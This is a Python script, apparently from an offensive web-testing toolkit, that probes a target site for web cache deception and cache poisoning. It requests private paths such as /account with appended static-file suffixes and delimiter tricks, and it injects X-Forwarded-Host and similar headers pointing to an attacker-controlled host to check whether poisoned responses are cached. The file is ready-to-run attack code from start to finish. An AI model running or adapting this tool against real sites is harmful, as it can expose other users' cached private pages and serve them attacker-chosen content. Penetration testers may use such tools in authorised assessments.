#!/usr/bin/env python3
"""offensive-cache-deception - web cache poisoning / deception probes.

Tests delimiter and path-normalisation mismatches that make a cache store one
resource while the origin serves another, checks for cache headers, and confirms
when a crafted path returns cached content that does not belong to that path.
"""
import argparse
import os
import sys
import urllib.parse

ROOT = os.path.abspath(os.path.join(os.path.dirname(__file__), *([".."] * 4)))
sys.path.insert(0, os.path.join(ROOT, "tools", "lib"))
from mred import log, net

SUFFIXES = [".css", ".js", ".jpg", ".png", ".ico", ".woff", ";.css", "%3b.css",
            "%00.css", "?.css", "#.css", "/.css", "%2f.css"]
DELIMS = [";", "%3b", "%23", "%3f", "%00", "%0a", "%0d", "/%2e", "%2e%2e/"]


def cache_headers(r):
    return {k: r.h(k) for k in ("x-cache", "cf-cache-status", "age", "cache-control",
                                "x-cache-hits", "x-served-by", "via") if r.h(k)}


def run(a):
    log.banner("cache deception")
    base_host = a.url.rstrip("/")
    victim_path = a.path or "/account"
    victim = base_host + victim_path

    log.info(f"target: {victim}")
    r0 = net.get(victim, timeout=a.timeout)
    hdr = cache_headers(r0)
    log.info(f"status {r0.status} len {r0.length} headers={hdr}")

    if not r0.status:
        log.err(r0.error)
        return 1

    variants = []
    for suf in SUFFIXES:
        variants.append((f"suffix {suf}", victim + suf))
    for d in DELIMS:
        variants.append((f"delim {d}", base_host + d + victim_path))
        variants.append((f"pre {d}", victim + d + "x"))

    hits = []
    for name, u in variants:
        r = net.get(u, timeout=a.timeout)
        same = r.length == r0.length and r.status == r0.status
        cached = any(k in cache_headers(r) for k in ("x-cache", "cf-cache-status", "age"))
        if same and cached:
            log.ok(f"{name:<16} MEMBERI ISI SAMA + cache header -> {u[:100]}")
            hits.append((name, u, r.status, r.length))
        elif same and not cached:
            log.info(f"{name:<16} isi sama, tanpa header cache")
        elif r.status == 200 and not same:
            log.info(f"{name:<16} 200 beda isi ({r.length}b)")

    # poisoning probe: header injection into cache key
    if a.poison:
        poison_headers = [("X-Forwarded-Host", a.poison), ("X-Host", a.poison),
                          ("X-Forwarded-Scheme", "http"), ("X-Original-URL", a.poison)]
        for name, val in poison_headers:
            u = victim + "?mred=1"
            r = net.get(u, headers={name: val}, timeout=a.timeout)
            r2 = net.get(u, timeout=a.timeout)
            if a.poison.split("//")[-1] in r2.text and a.poison not in r.text:
                log.ok(f"POISON via {name}: nilai tersimpan di cache")
                hits.append((f"poison {name}", u, r2.status, r2.length))

    if not hits:
        log.warn("nol indikasi cache deception")
    if a.evidence and hits:
        log.save(a.evidence, "cache.txt",
                 "\n".join("\t".join(map(str, h)) for h in hits))
    return 0


def add_args(p):
    p.add_argument("url")
    p.add_argument("--path", default="", help="/account atau /admin/profile")
    p.add_argument("--poison", default="", help="host yang lo kontrol, mis https://evil.invalid")
    p.add_argument("--timeout", type=float, default=15)
    p.add_argument("--evidence", default="")


if __name__ == "__main__":
    ap = argparse.ArgumentParser(prog="offensive_cache_deception", description=__doc__)
    add_args(ap)
    sys.exit(run(ap.parse_args()))
